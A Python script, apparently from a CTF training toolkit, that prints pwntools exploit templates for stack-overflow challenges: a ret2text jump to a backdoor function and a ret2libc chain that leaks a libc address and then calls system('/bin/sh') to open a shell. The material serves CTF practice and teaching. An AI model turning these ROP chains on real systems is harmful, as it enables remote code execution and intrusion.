#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""overflow_template.py — 栈溢出 exp 模板生成（CTFkit · Pwn 首批 5 个原创示范之一）

只生成 pwntools 风格的 exp.py 文本（不连接、不执行任何目标），把常见套路写成带注释的脚手架：
  ret2text（跳后门）/ ret2libc（泄露 → 二次攻击）两种模板骨架 + cyclic 偏移占位 + 本地/远程切换行。

用法示例：
    python scripts/pwn/overflow_template.py --host 127.0.0.1 --port 9999 --offset 40
    python scripts/pwn/overflow_template.py --offset 72 --style ret2libc --json
"""
import argparse
import json
import sys

TEMPLATE = '''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 【CTFkit 生成的 exp 模板】style={style}  offset={offset}
# 用法：改好下面标了 TODO 的地方；先本地 process 调通再切 remote。
from pwn import *
import os

context.log_level = 'info'
context.arch = '{arch}'

# TODO: 把二进制路径改成你的题目文件（本地调试时用）
ELF_PATH = './chall'
elf = ELF(ELF_PATH, checksec=False) if os.path.exists(ELF_PATH) else None
libc = None  # TODO(ret2libc)：libc = ELF('./libc.so.6')

HOST, PORT = '{host}', {port}


def start():
    if args.REMOTE:          # python exp.py REMOTE
        return remote(HOST, PORT)
    return process(ELF_PATH)  # 本地


def main():
    p = start()
    offset = {offset}        # 用 cyclic_tool.py 量出来的偏移：填充 offset 字节后就是返回地址

    # ---------- 第 0 步：先确认偏移对不对（可选） ----------
    # p.sendline(cyclic({probe})) ; 看崩溃时 pc 是否是 cyclic 模式里的值，再用 cyclic_tool.py --offset 反查

{body}

if __name__ == '__main__':
    main()
'''

BODY_RET2TEXT = '''    # ---------- ret2text：跳到程序里现成的后门（win / backdoor / call_system 等） ----------
    # 找后门：objdump -d ./chall | grep -A2 '<win>'   或者  ROPgadget / readelf -s
    win = elf.symbols.get('win') or elf.symbols.get('backdoor') or elf.symbols.get('getshell')  # TODO: 按题目改符号名
    assert win, '没找到后门符号，请手动填 win = 0x...'
    if context.arch == 'amd64':
        # 栈对齐：部分题目在跳转前需要多垫一个 ret，崩在 movaps 时把下一行 uncomment
        # rop = ROP(elf); ret = rop.find_gadget(['ret']).address
        payload = flat({offset: [win]})
    else:
        payload = flat({offset: [win, 0xdeadbeef]})  # x86：win 后面跟一个假返回地址

    p.sendlineafter(b'>', payload)   # TODO: 按题目提示符改 recvuntil / sendline
    p.interactive()
'''

BODY_RET2LIBC = '''    # ---------- ret2libc：先泄露 libc 地址，再回 main 打第二轮 ----------
    rop = ROP(elf)
    pop_rdi = rop.find_gadget(['pop rdi', 'ret']).address      # amd64
    ret = rop.find_gadget(['ret']).address                     # 栈对齐用
    puts_plt = elf.plt['puts']                                  # TODO: 换一个能泄露的函数（puts/write/printf）
    puts_got = elf.got['puts']
    main_addr = elf.symbols.get('main')

    stage1 = flat({offset: [ret, pop_rdi, puts_got, puts_plt, main_addr]})
    p.sendlineafter(b'>', stage1)
    leak = u64(p.recvline().strip().ljust(8, b'\\x00'))
    log.success('leak = %#x', leak)

    libc_base = leak - libc.symbols['puts']                    # TODO(ret2libc)：需要 libc.so.6（或先在本地确认）
    system = libc_base + libc.symbols['system']
    binsh = libc_base + next(libc.search(b'/bin/sh'))
    log.info('libc_base=%#x system=%#x binsh=%#x', libc_base, system, binsh)

    payload2 = flat({offset: [ret, pop_rdi, binsh, system]})
    p.sendlineafter(b'>', payload2)
    p.interactive()
'''


def main():
    ap = argparse.ArgumentParser(description="生成 pwntools 风格栈溢出 exp 模板（只输出文本，不连接不执行目标）",
                                 epilog="示例: overflow_template.py --host 127.0.0.1 --port 9999 --offset 40 --style ret2text")
    ap.add_argument("--host", default="127.0.0.1", help="远程主机（默认 127.0.0.1，仅填进模板）")
    ap.add_argument("--port", type=int, default=9999, help="远程端口（默认 9999，仅填进模板）")
    ap.add_argument("--offset", type=int, default=40, help="到返回地址的偏移（用 cyclic_tool.py 量）")
    ap.add_argument("--style", choices=["ret2text", "ret2libc"], default="ret2text", help="模板类型（默认 ret2text）")
    ap.add_argument("--arch", choices=["amd64", "i386"], default="amd64", help="目标架构（默认 amd64）")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()

    body = BODY_RET2TEXT if a.style == "ret2text" else BODY_RET2LIBC
    if a.arch == "i386" and a.style == "ret2libc":
        return warn_unsupported(a)
    text = TEMPLATE.format(style=a.style, offset=a.offset, arch=a.arch, host=a.host, port=a.port, probe=max(64, a.offset + 32), body=body)
    payload = {"ok": True, "style": a.style, "arch": a.arch, "host": a.host, "port": a.port, "offset": a.offset, "template": text}
    if a.json:
        print(json.dumps(payload, ensure_ascii=False, indent=1))
    else:
        print("[生成] style=%s arch=%s offset=%d host=%s port=%d —— 下面是 exp.py 模板（未执行）：\n" % (a.style, a.arch, a.offset, a.host, a.port))
        print(text)
    return 0


def warn_unsupported(a):
    msg = "i386 的 ret2libc 模板暂未提供（x86 参数走栈，套路不同）；先用 --style ret2text 或 --arch amd64"
    print(json.dumps({"ok": False, "error": msg}, ensure_ascii=False) if a.json else "[!] " + msg)
    return 2


if __name__ == "__main__":
    sys.exit(main())